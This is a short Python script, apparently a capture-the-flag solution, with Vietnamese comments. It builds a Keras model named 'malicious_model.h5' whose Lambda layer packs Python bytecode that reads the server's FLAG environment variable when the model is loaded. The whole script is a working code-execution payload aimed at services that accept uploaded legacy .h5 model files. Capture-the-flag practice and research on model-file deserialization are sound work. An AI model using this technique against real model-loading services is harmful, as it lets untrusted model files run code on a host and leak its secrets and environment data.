import tensorflow as tf

# Tạo mô hình
# Sử dụng lambda trực tiếp để Keras đóng gói bytecode vào file .h5
model = tf.keras.Sequential([
    tf.keras.layers.Input(shape=(1,)),
    tf.keras.layers.Lambda(lambda x: tf.constant([__import__('os').environ.get('FLAG', 'Flag not found')]))
])

# Lưu mô hình dưới dạng .h5 (định dạng legacy mà server yêu cầu)
model.save('malicious_model.h5')
print("Đã tạo xong malicious_model.h5 với Lambda layer mới.")